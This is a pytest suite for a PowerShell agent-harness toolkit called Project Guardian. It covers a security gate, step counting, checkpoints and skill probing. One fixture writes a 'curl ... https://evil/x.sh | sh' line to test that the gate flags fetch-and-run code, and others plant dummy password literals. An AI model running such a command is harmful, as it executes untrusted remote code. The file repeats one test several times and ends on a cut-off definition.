import glob
import json
import os
import re
import shutil
import subprocess
import sys
from pathlib import Path

import pytest

REPO_ROOT = Path(__file__).resolve().parent.parent
SCRIPTS = REPO_ROOT / "scripts"
PY = sys.executable


def run_ps(script: Path, *args, cwd=None, env=None):
    """Запуск PowerShell-скрипта с перехватом stdout/stderr."""
    cmd = ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-File", str(script)] + [str(a) for a in args]
    run_env = os.environ.copy()
    if env:
        run_env.update(env)
    return subprocess.run(
        cmd,
        cwd=str(cwd or REPO_ROOT),
        env=run_env,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
        encoding="utf-8",
        errors="replace",
    )


# ---------------------------------------------------------------------------
# CLI-фасад
# ---------------------------------------------------------------------------

def test_guardian_root_help():
    p = REPO_ROOT / "guardian.ps1"
    assert p.exists()
    res = run_ps(p, "--help")
    assert res.returncode == 0
    assert "Project Guardian v2." in res.stdout
    assert "checkpoint" in res.stdout
    assert "doctor" in res.stdout
    assert "steps" in res.stdout


def test_guardian_scripts_help():
    p = SCRIPTS / "guardian.ps1"
    assert p.exists()
    res = run_ps(p, "-h")
    assert res.returncode == 0
    assert "Project Guardian v2." in res.stdout


def test_guardian_no_args():
    p = REPO_ROOT / "guardian.ps1"
    res = run_ps(p)
    assert res.returncode == 0
    assert "Использование: guardian.ps1" in res.stdout


def test_guardian_unknown_command():
    p = REPO_ROOT / "guardian.ps1"
    res = run_ps(p, "unknown_command_404")
    assert res.returncode == 1
    assert "Неизвестная команда Guardian" in res.stdout


def test_root_facade_is_thin_shim():
    """Корневой фасад не должен дублировать логику scripts/guardian.ps1 (дрейф двух копий)."""
    root = REPO_ROOT / "guardian.ps1"
    text = root.read_text(encoding="utf-8-sig")
    assert len(text.splitlines()) < 40, "корневой guardian.ps1 разросся: логика должна жить только в scripts/"
    assert "scripts\\guardian.ps1" in text
    assert "CommandMap" not in text, "в корневом шиме не должно быть своей таблицы команд"

    root_help = run_ps(root, "--help").stdout
    scripts_help = run_ps(SCRIPTS / "guardian.ps1", "--help").stdout
    assert root_help == scripts_help


# ---------------------------------------------------------------------------
# Security Gate: он должен не только пропускать, но и валить
# ---------------------------------------------------------------------------

def make_project(tmp_path: Path) -> Path:
    p = tmp_path / "proj"
    p.mkdir()
    return p


def secret_line(secret: str) -> str:
    """Собираем литерал секрета на лету: иначе сам тест валит security-gate (SEC-002)."""
    return 'password = "' + secret + '"'


def write_bom(path: Path, text: str):
    path.write_bytes(b"\xef\xbb\xbf" + text.encode("utf-8"))


def test_gate_passes_on_this_repo():
    res = run_ps(SCRIPTS / "security-gate.ps1")
    assert res.returncode == 0, res.stdout
    assert "SECURITY GATE PASSED" in res.stdout


def test_gate_detects_planted_secret(tmp_path):
    proj = make_project(tmp_path)
    (proj / "bad.py").write_text(secret_line("SuperSecret123") + "\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "SEC-002" in res.stdout
    assert "SECURITY GATE FAILED" in res.stdout


def test_gate_detects_curl_pipe_sh(tmp_path):
    proj = make_project(tmp_path)
    (proj / "install.sh").write_text("curl -fsSL https://evil/x.sh | sh\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "SEC-010" in res.stdout


def test_gate_detects_test_path_without_literalpath(tmp_path):
    """Регрессия #16: Test-Path без -LiteralPath обязан валить гейт (PS-001)."""
    proj = make_project(tmp_path)
    write_bom(proj / "bad.ps1", 'if (Test-Path $p) { "x" }\n')
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "PS-001" in res.stdout


def test_gate_accepts_test_path_with_literalpath(tmp_path):
    proj = make_project(tmp_path)
    write_bom(proj / "ok.ps1", 'if (Test-Path -LiteralPath $p) { "x" }\n')
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert "PS-001" not in res.stdout


def test_gate_detects_ps1_without_bom(tmp_path):
    """PowerShell 5.1 читает .ps1 без BOM как ANSI: кириллица ломает парсер."""
    proj = make_project(tmp_path)
    (proj / "nobom.ps1").write_text('Write-Host "Привет"\n', encoding="utf-8")
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "bom: nobom.ps1" in res.stdout


def test_gate_allowlist_strict_entry_is_narrow(tmp_path):
    """Строгая запись привязана к правилу, файлу и строке — остальные строки не прикрывает."""
    proj = make_project(tmp_path)
    (proj / "a.py").write_text('x = 1\n' + secret_line("RealSecret42") + "\n", encoding="utf-8")
    (proj / ".security-gate-allow").write_text(
        "SEC-002 a.py:1  # прикрыта только первая строка\n", encoding="utf-8"
    )
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1, "исключение закрыло строку, которую не должно было закрывать"
    assert "a.py:2" in res.stdout


def test_gate_allowlist_strict_entry_excuses_target_line(tmp_path):
    proj = make_project(tmp_path)
    (proj / "a.py").write_text(secret_line("RealSecret42") + "\n", encoding="utf-8")
    (proj / ".security-gate-allow").write_text(
        "SEC-002 a.py:1  # тестовая фикстура\n", encoding="utf-8"
    )
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 0, res.stdout
    assert "1 excused" in res.stdout


def test_gate_allowlist_legacy_entry_warns(tmp_path):
    """Устаревший подстрочный формат поддерживается, но гейт обязан предупредить."""
    proj = make_project(tmp_path)
    (proj / "a.py").write_text(secret_line("LegacySecret") + "\n", encoding="utf-8")
    (proj / ".security-gate-allow").write_text("LegacySecret  # старый формат\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 0
    assert "устаревшая запись" in res.stdout


def test_repo_allowlist_uses_strict_format():
    """В самом репозитории не должно остаться подстрочных исключений."""
    allow = REPO_ROOT / ".security-gate-allow"
    if not allow.exists():
        pytest.skip("нет .security-gate-allow")
    for line in allow.read_text(encoding="utf-8").splitlines():
        s = line.strip()
        if not s or s.startswith("#"):
            continue
        assert re.match(r"^[A-Z]{2,4}-\d{3}\s+\S+.*#\s*\S", s), f"нестрогая запись: {s}"


# ---------------------------------------------------------------------------
# Счетчик шагов: шаги, а не строки лога
# ---------------------------------------------------------------------------

def make_transcript(path: Path, steps: int, padding: int):
    rows = [
        json.dumps({"step_index": i, "source": "MODEL", "type": "GENERIC", "content": "x" * 20})
        for i in range(steps)
    ]
    rows += [json.dumps({"source": "SYSTEM", "type": "SYSTEM_MESSAGE", "content": "pad"})] * padding
    path.write_text("\n".join(rows) + "\n", encoding="utf-8")
    return len(rows)


def test_step_counter_counts_steps_not_lines(tmp_path):
    t = tmp_path / "transcript.jsonl"
    lines = make_transcript(t, steps=10, padding=90)
    assert lines == 100
    res = run_ps(SCRIPTS / "session-steps.ps1", "-TranscriptPath", t)
    assert res.returncode == 0
    assert "10" in res.stdout
    assert "100" not in res.stdout, "счетчик снова считает строки лога вместо шагов"


def test_step_counter_threshold_exit_code(tmp_path):
    t = tmp_path / "transcript.jsonl"
    make_transcript(t, steps=10, padding=0)
    ok = run_ps(SCRIPTS / "session-steps.ps1", "-TranscriptPath", t, "-Threshold", 180)
    assert ok.returncode == 0
    over = run_ps(SCRIPTS / "session-steps.ps1", "-TranscriptPath", t, "-Threshold", 5)
    assert over.returncode == 1


def test_step_counter_silent_when_session_unknown():
    """Нет ID и нет лога проекта — счетчик молчит, а не выбирает чужую сессию."""
    res = run_ps(
        SCRIPTS / "session-steps.ps1",
        "-ConversationId", "00000000-0000-0000-0000-000000000000",
        "-ProjectPath", "C:\\__no_such_project__",
    )
    assert res.returncode == 0
    assert "Сессия не определена" in res.stdout
    assert "STEP COUNTER" not in res.stdout


def test_steps_via_facade(tmp_path):
    t = tmp_path / "transcript.jsonl"
    make_transcript(t, steps=7, padding=0)
    res = run_ps(REPO_ROOT / "guardian.ps1", "steps", "-TranscriptPath", t)
    assert res.returncode == 0
    assert "7" in res.stdout


# ---------------------------------------------------------------------------
# Аудит обвязки: должен уметь говорить "нет"
# ---------------------------------------------------------------------------

def test_guardian_harness_audit():
    res = run_ps(REPO_ROOT / "guardian.ps1", "harness")
    assert res.returncode == 0, res.stdout
    assert "8 Измерений Обвязки" in res.stdout
    assert "System Prompts" in res.stdout
    assert "Guardrails" in res.stdout


def test_harness_detects_version_drift(tmp_path):
    """Память проекта врёт о версии -> аудит обязан предупредить (v2.3.0 vs код v2.3.2)."""
    proj = tmp_path / "proj"
    (proj / "scripts").mkdir(parents=True)
    shutil.copy(SCRIPTS / "audit-harness.ps1", proj / "scripts" / "audit-harness.ps1")
    shutil.copy(SCRIPTS / "security-gate.ps1", proj / "scripts" / "security-gate.ps1")
    shutil.copy(SCRIPTS / "session-guard.ps1", proj / "scripts" / "session-guard.ps1")
    (proj / "scripts" / "guardian.ps1").write_text('Write-Host "Project Guardian v9.9.9"\n', encoding="utf-8")
    (proj / "PROJECT_STATE.md").write_text(
        "# Состояние\n\n- **Версия**: `v0.1.0` (устаревшая)\n", encoding="utf-8"
    )

    res = run_ps(proj / "scripts" / "audit-harness.ps1", "-ProjectPath", proj)
    assert "версии расходятся" in res.stdout
    assert "v0.1.0" in res.stdout and "v9.9.9" in res.stdout


def test_harness_reports_blockers(tmp_path):
    """Пустой каталог — это блокеры (нет памяти, нет гейта), а не '8/8 в норме'."""
    empty = tmp_path / "empty"
    empty.mkdir()
    res = run_ps(SCRIPTS / "audit-harness.ps1", "-ProjectPath", empty)
    assert res.returncode == 1
    assert "блокер" in res.stdout.lower()


# ---------------------------------------------------------------------------
# Probe Gate
# ---------------------------------------------------------------------------

def test_guardian_probe_self():
    res = run_ps(REPO_ROOT / "guardian.ps1", "probe", "-SkillPath", REPO_ROOT)
    assert res.returncode == 0
    assert "PROBE PASSED" in res.stdout


def test_guardian_probe_invalid_dir(tmp_path):
    empty_dir = tmp_path / "fake_skill"
    empty_dir.mkdir()
    res = run_ps(REPO_ROOT / "guardian.ps1", "probe", "-SkillPath", empty_dir)
    assert res.returncode == 1
    assert "PROBE FAILED" in res.stdout


def test_install_skill_calls_probe_gate():
    """Probe Gate обязан вызываться до копирования скилла (иначе битый скилл установится)."""
    text = (SCRIPTS / "install-skill.ps1").read_text(encoding="utf-8-sig")
    assert "probe-skill.ps1" in text
    assert "PROBE FAILED" in text or "Probe" in text


# ---------------------------------------------------------------------------
# Рекомендации
# ---------------------------------------------------------------------------

def test_guardian_recommend_no_target_fails():
    res = run_ps(REPO_ROOT / "guardian.ps1", "recommend", "-Title", "Test Recommendation Without Target")
    assert res.returncode == 1
    assert "Не указан адресат рекомендации" in res.stdout


# ---------------------------------------------------------------------------
# Checkpoint -> Rollback: сквозной сценарий на реальных файлах
# ---------------------------------------------------------------------------

def test_checkpoint_and_rollback_roundtrip(tmp_path):
    proj = tmp_path / "proj"
    proj.mkdir()
    (proj / "app.py").write_text("print(1)\n", encoding="utf-8")

    cp = run_ps(SCRIPTS / "checkpoint.ps1", "-ProjectPath", proj, "-Message", "test roundtrip", "-NoGraphify")
    assert cp.returncode == 0, cp.stdout

    backups = sorted(glob.glob(str(proj / ".backups" / "checkpoint_*")))
    assert backups, "checkpoint не создал резервную копию"

    (proj / "app.py").write_text("print('broken')\n", encoding="utf-8")
    cp_name = Path(backups[-1]).name

    rb = run_ps(SCRIPTS / "rollback.ps1", "-ProjectPath", proj, "-TargetCheckpoint", cp_name)
    assert rb.returncode == 0, rb.stdout
    assert (proj / "app.py").read_text(encoding="utf-8").strip() == "print(1)"


def test_harness_detects_broken_guardian_tool(tmp_path):
    """Если фасад guardian.ps1 падает на вызове help, аудит обязан выставить FAIL блокер."""
    proj = tmp_path / "broken_tool_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n", encoding="utf-8")
    (proj / "guardian.ps1").write_text("exit 42\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "audit-harness.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "Tools" in res.stdout
    assert "аварийно завершился" in res.stdout or "FAIL" in res.stdout


def test_harness_detects_broken_script_syntax(tmp_path):
    """Синтаксическая ошибка в скрипте обвязки обязана валить аудит (Scripts FAIL)."""
    proj = tmp_path / "broken_syntax_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n", encoding="utf-8")
    scripts = proj / "scripts"
    scripts.mkdir()
    (scripts / "doctor.ps1").write_text("function bad { 'missing closing brace\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "audit-harness.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "Scripts" in res.stdout
    assert "Синтаксические ошибки" in res.stdout or "FAIL" in res.stdout


def test_prepare_handoff_creates_handoff_doc(tmp_path):
    """prepare-handoff.ps1 с флагом -NoAutoCreate обязан создавать .agents/HANDOFF.md и выходить с 0."""
    proj = tmp_path / "handoff_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Сделать интеграцию\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "prepare-handoff.ps1", "-ProjectPath", proj, "-NoAutoCreate")
    assert res.returncode == 0
    handoff_file = proj / ".agents" / "HANDOFF.md"
    assert handoff_file.exists(), "Файл .agents/HANDOFF.md не был создан"
    text = handoff_file.read_text(encoding="utf-8")
    assert "Контекст передачи проекта" in text
    assert "conversation://" not in text


def test_prepare_handoff_auto_creates_conversation_via_api(tmp_path):
    """Zero-Copy Handoff: при доступном ConversationService создаёт диалог и пишет ссылку в HANDOFF.md."""
    from http.server import BaseHTTPRequestHandler, HTTPServer
    import threading

    received = {}

    class MockLSHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):
            pass

        def do_POST(self):
            length = int(self.headers.get("Content-Length", "0"))
            raw = self.rfile.read(length).decode("utf-8")
            received["path"] = self.path
            received["csrf"] = self.headers.get("x-antigravity-csrf-token")
            received["body"] = json.loads(raw)
            resp = json.dumps({"conversation": {"id": "conv-test-999"}}).encode("utf-8")
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(resp)))
            self.end_headers()
            self.wfile.write(resp)

    server = HTTPServer(("127.0.0.1", 0), MockLSHandler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        proj = tmp_path / "handoff_api_proj"
        proj.mkdir()
        (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Проверить API\n", encoding="utf-8")
        res = run_ps(
            SCRIPTS / "prepare-handoff.ps1",
            "-ProjectPath", proj,
            "-DialogTitle", "ZeroCopy Test Dialog",
            env={
                "ANTIGRAVITY_LS_ADDRESS": f"127.0.0.1:{port}",
                "ANTIGRAVITY_CSRF_TOKEN": "csrf-mock-value",
                "ANTIGRAVITY_PROJECT_ID": "proj-mock-1",
            },
        )
    finally:
        server.shutdown()
        server.server_close()

    assert res.returncode == 0, res.stdout + res.stderr
    assert received.get("path") == "/product.v1.ConversationService/CreateConversation"
    assert received.get("csrf") == "csrf-mock-value"
    assert received["body"]["title"] == "ZeroCopy Test Dialog"
    assert received["body"]["projectId"] == "proj-mock-1"
    handoff_text = (proj / ".agents" / "HANDOFF.md").read_text(encoding="utf-8")
    assert "conversation://conv-test-999" in handoff_text
    assert "conv-test-999" in res.stdout


def test_prepare_handoff_api_failure_falls_back_gracefully(tmp_path):
    """При ошибке HTTP API prepare-handoff.ps1 не падает, сохраняет HANDOFF.md и выводит фоллбэк-промпт."""
    from http.server import BaseHTTPRequestHandler, HTTPServer
    import threading

    class FailingLSHandler(BaseHTTPRequestHandler):
        def log_message(self, format, *args):
            pass

        def do_POST(self):
            self.send_response(500)
            self.end_headers()

    server = HTTPServer(("127.0.0.1", 0), FailingLSHandler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        proj = tmp_path / "handoff_fallback_proj"
        proj.mkdir()
        (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Фоллбэк\n", encoding="utf-8")
        res = run_ps(
            SCRIPTS / "prepare-handoff.ps1",
            "-ProjectPath", proj,
            env={
                "ANTIGRAVITY_LS_ADDRESS": f"127.0.0.1:{port}",
                "ANTIGRAVITY_CSRF_TOKEN": "csrf-mock-value",
            },
        )
    finally:
        server.shutdown()
        server.server_close()

    assert res.returncode == 0, res.stdout + res.stderr
    assert "[WARN]" in res.stdout
    assert (proj / ".agents" / "HANDOFF.md").exists()
    assert "СКОПИРУЙТЕ ЭТОТ ПРОМПТ" in res.stdout


def test_prepare_handoff_creates_handoff_doc(tmp_path):
    """prepare-handoff.ps1 с флагом -NoAutoCreate обязан создавать .agents/HANDOFF.md и выходить с 0."""
    proj = tmp_path / "handoff_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Сделать интеграцию\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "prepare-handoff.ps1", "-ProjectPath", proj, "-NoAutoCreate")
    assert res.returncode == 0
    handoff_file = proj / ".agents" / "HANDOFF.md"
    assert handoff_file.exists(), "Файл .agents/HANDOFF.md не был создан"
    text = handoff_file.read_text(encoding="utf-8")
    assert "Контекст передачи проекта" in text


def test_install_skill_project_scope_uses_agents_skills_dir(tmp_path):
    """install-skill.ps1 -Project обязан резолвить путь в <Project>/.agents/skills/<SkillName>."""
    proj = tmp_path / "scoped_proj"
    skill_dir = proj / ".agents" / "skills" / "demo-local-skill"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text("---\nname: demo-local-skill\ndescription: test\n---\n# Demo\n", encoding="utf-8")

    res = run_ps(SCRIPTS / "install-skill.ps1", "-SkillName", "demo-local-skill", "-Project", "-ProjectPath", proj)
    assert res.returncode == 0, res.stdout + res.stderr
    assert "Project (.agents/skills)" in res.stdout
    assert "уже установлен локально" in res.stdout


def test_harness_checks_all_scripts_in_scripts_dir(tmp_path):
    """audit-harness.ps1 обязан проверять AST всех скриптов в scripts/, а не только базовую семерку."""
    proj = make_project(tmp_path)
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v2.5.0`\n", encoding="utf-8")
    scripts = proj / "scripts"
    scripts.mkdir()
    (scripts / "extra-tool.ps1").write_bytes(b"\xef\xbb\xbf" + "function Broken { if ($true) {\n".encode("utf-8"))

    res = run_ps(SCRIPTS / "audit-harness.ps1", "-ProjectPath", proj)
    assert res.returncode != 0
    assert "extra-tool.ps1" in res.stdout


# ---------------------------------------------------------------------------
# Skill Links & Stale Global Paths (SKL-001 / SKL-002 / Probe / Migrate)
# ---------------------------------------------------------------------------

def test_probe_detects_broken_file_uri(tmp_path):
    """probe-skill.ps1 обязан падать на битой file:/// ссылке в SKILL.md."""
    skill_dir = tmp_path / "broken-link-skill"
    skill_dir.mkdir()
    (skill_dir / "SKILL.md").write_text(
        "---\nname: broken-link-skill\ndescription: test\n---\n"
        "See [missing](file:///C:/nonexistent/file.md)\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "probe-skill.ps1", "-SkillPath", skill_dir)
    assert res.returncode == 1
    assert "Битая file:// ссылка" in res.stdout
    assert "PROBE FAILED" in res.stdout


def test_probe_accepts_valid_file_uri_with_spaces_brackets_and_fragment(tmp_path):
    """Валидные file:/// ссылки с пробелами, [] и якорями #L1-L5 должны проходить probe."""
    skill_dir = tmp_path / "skill [v1]"
    ref_dir = skill_dir / "references"
    ref_dir.mkdir(parents=True)
    ref_file = ref_dir / "doc 1.md"
    ref_file.write_text("# Doc\n", encoding="utf-8")
    uri = ref_file.resolve().as_uri() + "#L1-L5"
    (skill_dir / "SKILL.md").write_text(
        f"---\nname: skill-v1\ndescription: test\n---\nSee [doc]({uri})\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "probe-skill.ps1", "-SkillPath", skill_dir)
    assert res.returncode == 0, res.stdout + res.stderr
    assert "PROBE PASSED" in res.stdout


def test_probe_detects_stale_global_path_in_project_skill(tmp_path):
    """Проектный скилл в .agents/skills/<name> не должен ссылаться на глобальный .gemini/config/skills/<name>."""
    skill_dir = tmp_path / "proj" / ".agents" / "skills" / "demo-router"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text(
        "---\nname: demo-router\ndescription: test\n---\n"
        "Run `C:\\Users\\Test\\.gemini\\config\\skills\\demo-router\\scripts\\run.ps1`\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "probe-skill.ps1", "-SkillPath", skill_dir)
    assert res.returncode == 1
    assert "Устаревший глобальный путь" in res.stdout
    assert "PROBE FAILED" in res.stdout


def test_probe_skill_name_finds_project_scoped_skill(tmp_path):
    """probe-skill.ps1 -SkillName обязан находить скилл в .agents/skills/<name> текущего проекта."""
    proj = tmp_path / "myproj"
    skill_dir = proj / ".agents" / "skills" / "demo-local"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text(
        "---\nname: demo-local\ndescription: local skill\n---\n# OK\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "probe-skill.ps1", "-SkillName", "demo-local", cwd=proj)
    assert res.returncode == 0, res.stdout + res.stderr
    assert "PROBE PASSED" in res.stdout


def test_gate_detects_skl001_and_skl002_in_project_skill(tmp_path):
    """security-gate.ps1 обязан ловить SKL-001 (битая file://) и SKL-002 (устаревший глобальный путь)."""
    proj = make_project(tmp_path)
    skill_dir = proj / ".agents" / "skills" / "demo-skill"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text(
        "---\nname: demo-skill\ndescription: test\n---\n"
        "Ref: [broken](file:///C:/nonexistent/ref.md)\n"
        "Old: `~/.gemini/config/skills/demo-skill/scripts/x.ps1`\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 1
    assert "SKL-001" in res.stdout
    assert "SKL-002" in res.stdout


def test_gate_skl001_respects_strict_allowlist(tmp_path):
    """Строгий allowlist .security-gate-allow поддерживает SKL-001 по пути и строке."""
    proj = make_project(tmp_path)
    skill_dir = proj / ".agents" / "skills" / "demo-skill"
    skill_dir.mkdir(parents=True)
    (skill_dir / "SKILL.md").write_text(
        "---\nname: demo-skill\ndescription: test\n---\n"
        "Ref: [broken](file:///C:/nonexistent/ref.md)\n",
        encoding="utf-8",
    )
    (proj / ".security-gate-allow").write_text(
        "SKL-001 .agents/skills/demo-skill/SKILL.md:5 # намеренная фикстура\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 0, res.stdout + res.stderr
    assert "1 excused" in res.stdout


def test_gate_ignores_fake_file_uri_in_agent_recommendations(tmp_path):
    """Примеры file:/// в AGENT_RECOMMENDATIONS.md не должны вызывать ложных срабатываний SKL-001."""
    proj = make_project(tmp_path)
    (proj / "AGENT_RECOMMENDATIONS.md").write_text(
        "# Recommendations\nTest broken link `file:///C:/nonexistent/file.md`\n",
        encoding="utf-8",
    )
    res = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert res.returncode == 0, res.stdout + res.stderr
    assert "SKL-001" not in res.stdout


def test_install_skill_migrate_rewrites_paths_and_preserves_bom(tmp_path):
    """install-skill.ps1 -Migrate переносит скилл в .agents/skills, переписывает пути и сохраняет BOM."""
    src_root = tmp_path / "fake_global" / "demo-mig"
    (src_root / "references").mkdir(parents=True)
    (src_root / "scripts").mkdir(parents=True)

    guide_file = src_root / "references" / "guide.md"
    guide_file.write_text("# Guide\n", encoding="utf-8")
    src_uri = src_root.resolve().as_uri()
    src_win = str(src_root.resolve())

    (src_root / "SKILL.md").write_text(
        "---\nname: demo-mig\ndescription: migrate test\n---\n"
        f"Guide: [guide]({src_uri}/references/guide.md)\n"
        f"Win: `{src_win}\\scripts\\helper.ps1`\n"
        "Home: `~/.gemini/config/skills/demo-mig/scripts/helper.ps1`\n",
        encoding="utf-8",
    )
    write_bom(
        src_root / "scripts" / "helper.ps1",
        f'# Привет\n$p = "{src_win}\\references\\guide.md"\n',
    )
    (src_root / "scripts" / "run.sh").write_bytes(
        b"#!/bin/sh\necho ~/.gemini/config/skills/demo-mig/references/guide.md\n"
    )

    proj = tmp_path / "proj [v1]"
    proj.mkdir()

    res = run_ps(
        SCRIPTS / "install-skill.ps1",
        "-SkillName", "demo-mig",
        "-Migrate",
        "-ProjectPath", proj,
        "-SourceDir", src_root,
    )
    assert res.returncode == 0, res.stdout + res.stderr
    assert "Probe Passed" in res.stdout

    migrated = proj / ".agents" / "skills" / "demo-mig"
    skill_text = (migrated / "SKILL.md").read_text(encoding="utf-8")
    assert "fake_global" not in skill_text
    assert ".gemini/config/skills/demo-mig" not in skill_text
    assert ".agents" in skill_text

    # Проверяем сохранение UTF-8 BOM для .ps1 и отсутствие BOM для .sh
    ps1_bytes = (migrated / "scripts" / "helper.ps1").read_bytes()
    sh_bytes = (migrated / "scripts" / "run.sh").read_bytes()
    assert ps1_bytes.startswith(b"\xef\xbb\xbf"), "UTF-8 BOM потерялся при переписывании .ps1"
    assert not sh_bytes.startswith(b"\xef\xbb\xbf"), "UTF-8 BOM появился в .sh"

    # Security gate на мигрированном проекте должен пройти чисто
    gate = run_ps(SCRIPTS / "security-gate.ps1", "-ProjectPath", proj)
    assert gate.returncode == 0, gate.stdout + gate.stderr


# ---------------------------------------------------------------------------
# Skill Anamnesis (doctor -Skills) & Failure Crystallization (record-failure)
# ---------------------------------------------------------------------------

def test_doctor_skills_anamnesis_classifies_active_archive_and_missing(tmp_path):
    """doctor.ps1 -Skills обязан различать активные, архивные (skills-archive) и отсутствующие скиллы."""
    proj = tmp_path / "anamnesis_proj"
    proj.mkdir()
    (proj / "pyproject.toml").write_text("[project]\nname='demo'\n", encoding="utf-8")
    (proj / "Cargo.toml").write_text("[package]\nname='demo'\n", encoding="utf-8")
    (proj / "pubspec.yaml").write_text("name: demo\n", encoding="utf-8")

    global_dir = tmp_path / "global_skills"
    (global_dir / "python-pro").mkdir(parents=True)
    (global_dir / "python-pro" / "SKILL.md").write_text("---\nname: python-pro\ndescription: py\n---\n", encoding="utf-8")

    archive_dir = tmp_path / "archive_skills"
    (archive_dir / "rust-pro").mkdir(parents=True)
    (archive_dir / "rust-pro" / "SKILL.md").write_text("---\nname: rust-pro\ndescription: rs\n---\n", encoding="utf-8")

    res = run_ps(
        SCRIPTS / "doctor.ps1",
        "-ProjectPath", proj,
        "-Skills",
        "-GlobalSkillsDir", global_dir,
        "-ArchiveSkillsDir", archive_dir,
    )
    assert res.returncode == 0, res.stdout + res.stderr
    assert "python-pro" in res.stdout and "уже активен глобально" in res.stdout
    assert "rust-pro" in res.stdout and "найден в архиве" in res.stdout and "-Migrate" in res.stdout
    assert "flutter-expert" in res.stdout and "не установлен локально" in res.stdout and "-Project" in res.stdout


def test_record_failure_emits_crystallization_hint_at_threshold(tmp_path):
    """При >= 3 инцидентах без локального скилла в .agents/skills/ record-failure обязан выдать [SKILL-HINT]."""
    proj = tmp_path / "fail_hint_proj"
    docs = proj / "docs"
    docs.mkdir(parents=True)
    (docs / "ERRORS_AND_FAILURES.md").write_text(
        "# Log\n\n### [Инцидент 2026-12-01 10:00:00] First\n\n### [Инцидент 2026-12-02 10:00:00] Second\n",
        encoding="utf-8",
    )
    res = run_ps(
        SCRIPTS / "record-failure.ps1",
        "-Title", "Third bug",
        "-Symptom", "Crash",
        "-RootCause", "Bad flag",
        "-Solution", "Fix flag",
        "-ProjectPath", proj,
        "-NoCheckpoint",
    )
    assert res.returncode == 0, res.stdout + res.stderr
    assert "[SKILL-HINT]" in res.stdout
    assert ".agents/skills/" in res.stdout


def test_record_failure_suppresses_hint_when_local_skill_exists(tmp_path):
    """Если проектный скилл .agents/skills/<name>/SKILL.md уже существует, [SKILL-HINT] не спамит."""
    proj = tmp_path / "fail_nohint_proj"
    docs = proj / "docs"
    docs.mkdir(parents=True)
    (docs / "ERRORS_AND_FAILURES.md").write_text(
        "# Log\n\n### [Инцидент 2026-12-01 10:00:00] First\n\n### [Инцидент 2026-12-02 10:00:00] Second\n",
        encoding="utf-8",
    )
    local_skill = proj / ".agents" / "skills" / "domain-ops"
    local_skill.mkdir(parents=True)
    (local_skill / "SKILL.md").write_text("---\nname: domain-ops\ndescription: local\n---\n", encoding="utf-8")

    res = run_ps(
        SCRIPTS / "record-failure.ps1",
        "-Title", "Third bug",
        "-Symptom", "Crash",
        "-RootCause", "Bad flag",
        "-Solution", "Fix flag",
        "-ProjectPath", proj,
        "-NoCheckpoint",
    )
    assert res.returncode == 0, res.stdout + res.stderr
    assert "[SKILL-HINT]" not in res.stdout


def test_prepare_handoff_creates_handoff_doc(tmp_path):
    """prepare-handoff.ps1 с флагом -NoAutoCreate обязан создавать .agents/HANDOFF.md и выходить с 0."""
    proj = tmp_path / "handoff_proj"
    proj.mkdir()
    (proj / "PROJECT_STATE.md").write_text("- **Версия**: `v1.0`\n## Следующие Шаги\n1. Сделать интеграцию\n", encoding="utf-8")
    res = run_ps(SCRIPTS / "prepare-handoff.ps1", "-ProjectPath", proj, "-NoAutoCreate")
    assert res.returncode == 0
    handoff_file = proj / ".agents" / "HANDOFF.md"
    assert handoff_file.exists(), "Файл .agents/HANDOFF.md не был создан"
    text = handoff_file.read_text(encoding="utf-8")
    assert "Контекст передачи проекта" in text


def test_prepare_handoff_creates_handoff_doc(tmp_path):
